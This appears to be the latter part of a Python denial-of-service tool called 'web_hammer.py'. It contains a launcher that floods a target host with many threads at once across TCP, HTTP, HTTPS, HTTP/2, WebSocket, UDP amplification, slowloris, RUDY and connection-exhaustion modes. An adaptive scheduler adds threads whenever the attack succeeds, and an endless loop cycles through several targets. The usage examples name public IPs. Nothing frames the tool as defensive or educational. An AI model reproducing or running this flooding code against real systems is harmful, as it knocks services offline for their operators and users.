# ══════════════════════════════════════════════════════════════

def adaptive_scheduler(host, port, tpm):
    """
    Watches vector_weights and rescales threads every 30s.
    Boosts vectors that are scoring hits; throttles errors.
    """
    while True:
        time.sleep(30)
        with lock:
            tot_ok = sum(v for k, v in cnt.items() if k != "err")
            tot_err = cnt.get("err", 0) + 1
            err_rate = tot_err / max(1, tot_ok + tot_err)

        if err_rate > 0.6:
            # too many errors — maybe target is down; back off
            print(f"\n\033[91m  [adapt] err_rate={err_rate:.2f} → backoff 5s\033[0m")
            time.sleep(5)
        elif err_rate < 0.05:
            # very successful — spawn extra threads
            print(f"\n\033[92m  [adapt] err_rate={err_rate:.2f} → ramping +{tpm // 4}\033[0m")
            for _ in range(tpm // 4):
                t = threading.Thread(target=tcp_flood, args=(host, port), daemon=True)
                t.start()


# ══════════════════════════════════════════════════════════════
#  LIVE STATS
# ══════════════════════════════════════════════════════════════

def stats():
    start = time.time()
    C = ["\033[38;5;196m", "\033[38;5;202m", "\033[38;5;208m",
         "\033[38;5;214m", "\033[38;5;220m", "\033[38;5;118m",
         "\033[38;5;51m", "\033[38;5;93m", "\033[38;5;201m"]
    R = "\033[0m"
    tick = 0
    keys = ["tcp", "http", "https", "h2", "ws", "udp", "conn", "slow", "rudy", "async"]
    while True:
        time.sleep(1)
        tick += 1
        ela = max(int(time.time() - start), 1)
        tot = sum(cnt[k] for k in keys)
        pps = tot / ela
        blen = min(int(pps / 300), 24)
        bar = ""
        for i in range(24):
            bar += C[(tick + i) % len(C)] + ("▓" if i < blen else "░")
        line = f"\r\033[95m[{ela}s]\033[0m "
        for i, k in enumerate(keys):
            line += f"{C[i % len(C)]}{k.upper()}:{R}{cnt[k]:>7} "
        line += f" \033[91mERR:{R}{cnt['err']:>5}"
        line += f" \033[93mPPS:{R}{pps:>7.0f}"
        line += f" [{bar}{R}] "
        sys.stdout.write(line)
        sys.stdout.flush()


# ══════════════════════════════════════════════════════════════
#  LAUNCH
# ══════════════════════════════════════════════════════════════

def launch(host, port, tpm):
    print(f"\n\033[38;5;196m  [*] Target    :\033[0m {host}:{port}")
    print(f"\033[38;5;208m  [*] Threads   :\033[0m {tpm}/mode")
    print(f"\033[38;5;226m  [*] Duration  :\033[0m ∞ INFINITE — Ctrl+C to stop")
    print(f"\033[38;5;118m  [*] Modes     :\033[0m TCP · HTTP · HTTPS · H2 · WS · UDP · CONN · SLOW · RUDY · ASYNC")
    print(f"\033[38;5;93m  [*] Adaptive  :\033[0m ON (auto-ramp on success, backoff on error)")
    print(f"\033[91m  [!] FIRING — NO LIMIT\033[0m\n")

    pool = []
    # core high-volume vectors
    for _ in range(tpm):
        pool += [
            threading.Thread(target=tcp_flood, args=(host, port), daemon=True),
            threading.Thread(target=http_flood, args=(host, port), daemon=True),
            threading.Thread(target=https_flood, args=(host,), daemon=True),
            threading.Thread(target=http2_flood, args=(host,), daemon=True),
            threading.Thread(target=ws_flood, args=(host, 80, False), daemon=True),
            threading.Thread(target=ws_flood, args=(host, 443, True), daemon=True),
            threading.Thread(target=udp_amp_flood, args=(host, 53), daemon=True),
        ]
    for _ in range(max(tpm // 4, 10)):
        pool += [
            threading.Thread(target=slowloris, args=(host, port, False), daemon=True),
            threading.Thread(target=slowloris, args=(host, 443, True), daemon=True),
            threading.Thread(target=rudy, args=(host, port, False), daemon=True),
            threading.Thread(target=rudy, args=(host, 443, True), daemon=True),
            threading.Thread(target=conn_exhaust, args=(host, port), daemon=True),
        ]
    pool.append(threading.Thread(target=run_async, args=(host, 443), daemon=True))
    pool.append(threading.Thread(target=stats, daemon=True))
    pool.append(threading.Thread(target=adaptive_scheduler, args=(host, port, tpm), daemon=True))

    for t in pool:
        t.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        tot = sum(cnt[k] for k in ["tcp", "http", "https", "h2", "ws", "udp", "conn", "slow", "rudy", "async"])
        print(f"\n\n\033[92m  [+] STOPPED  ·  Total: \033[97m{tot:,}\033[0m")
        for k in ["tcp", "http", "https", "h2", "ws", "udp", "conn", "slow", "rudy", "async", "err"]:
            bar = "▓" * min(cnt[k] // 5000, 25)
            print(f"\033[38;5;208m  {k.upper():<8} \033[93m{bar:<25} \033[97m{cnt[k]:,}\033[0m")
        print(f"\n\033[38;5;196m  ▓▒░  DEV BY MUBIN BRO  ·  WEB HAMMER v9.0  ░▒▓\033[0m\n")
        sys.exit(0)


# ══════════════════════════════════════════════════════════════
#  INFINITE LOOP WRAPPER (multi-target)
# ══════════════════════════════════════════════════════════════

def infinite_loop(hosts, ports, tpm):
    idx = 0
    while True:
        host = hosts[idx % len(hosts)]
        port = ports[idx % len(ports)]
        idx += 1

        print(f"\n\033[95m  [⟳] LOOP #{idx} → {host}:{port}\033[0m")
        try:
            launch(host, port, tpm)
        except KeyboardInterrupt:
            print("\n\033[91m  [!] Ctrl+C detected — exiting loop.\033[0m")
            sys.exit(0)
        except Exception as e:
            print(f"\033[91m  [!] Loop error: {e} — restarting in 3s...\033[0m")
            time.sleep(3)


# ══════════════════════════════════════════════════════════════
#  ENTRY
# ══════════════════════════════════════════════════════════════

if __name__ == "__main__":
    banner()

    if len(sys.argv) < 4:
        print("  Usage : python web_hammer.py <host> <port> <threads>")
        print("  Ex    : python web_hammer.py 192.168.1.1 80 500")
        print("  Multi : python web_hammer.py 1.1.1.1,2.2.2.2 80,443 500")
        print("  Stop  : Ctrl+C\n")
        sys.exit(1)

    raw_hosts = sys.argv[1].split(",")
    raw_ports = [int(p) for p in sys.argv[2].split(",")]
    tpm = int(sys.argv[3])

    infinite_loop(raw_hosts, raw_ports, tpm)